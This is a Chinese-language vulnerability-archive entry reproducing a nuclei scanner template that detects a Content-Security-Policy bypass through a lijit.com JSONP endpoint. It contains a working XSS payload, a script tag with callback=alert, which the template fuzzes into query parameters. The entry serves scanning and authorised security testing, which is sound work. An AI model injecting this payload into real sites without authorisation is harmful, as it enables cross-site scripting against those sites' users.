---
title: 'lijit-ap-csp-bypass: Content-Security-Policy Bypass - Lijit AP'
cve: ''
severity: 中危
type: ''
vendor: ''
product: lijitapcspbypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/lijit-ap-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/2U9MGbgshD8OJNeqJDPRYu9OEcYvqLxipfcLC3x3m9uYJ0R0VnvULc1uBOkSYrUfqjlta4Al2knK2Lin_F-v6hqIbCjCuDW9LlY6wNkF5fUO
references:
- https://s4e.io/tools/lijit-ap-content-security-policy-bypass-scanner
- https://cve.imfht.com/poc_detail/bda071cc50d459dd1bb75aabefc630c8001f0019
- https://shauryasharma05.medium.com/everything-about-csp-content-security-policy-and-bypassing-it-like-a-pro-290d3b06b721
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://cspbypass.com/
---

# lijit-ap-csp-bypass: Content-Security-Policy Bypass - Lijit AP

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2U9MGbgshD8OJNeqJDPRYu9OEcYvqLxipfcLC3x3m9uYJ0R0VnvULc1uBOkSYrUfqjlta4Al2knK2Lin_F-v6hqIbCjCuDW9LlY6wNkF5fUO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：lijitapcspbypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: lijit-ap-csp-bypass

info:
  name: Content-Security-Policy Bypass - Lijit AP
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,lijit-ap,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "lijit.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: lijit_ap_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://ap.lijit.com/rtb/bid?callback=alert&br={%22id%22:%221%22,%22site%22:{%22domain%22:%22x%22,%22page%22:%22x%22}}"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "lijit_ap_csp_xss == true"
# digest: 4a0a00473045022100afab962a5e0b41a86650cbe582e5c9be9903862b7e1f19652c3e9a2526118aa9022077cb0c01c1f0ee08e5911df019f0ebe78d38580d36af64e74bb184db7493770a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lijit-ap-csp-bypass-content-security-policy-bypass-lijit-ap.yaml`](../../pocs/2025/2025_lijit-ap-csp-bypass-content-security-policy-bypass-lijit-ap.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/lijit-ap-csp-bypass.yaml
- https://s4e.io/tools/lijit-ap-content-security-policy-bypass-scanner
- https://cve.imfht.com/poc_detail/bda071cc50d459dd1bb75aabefc630c8001f0019
- https://shauryasharma05.medium.com/everything-about-csp-content-security-policy-and-bypassing-it-like-a-pro-290d3b06b721
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://cspbypass.com/
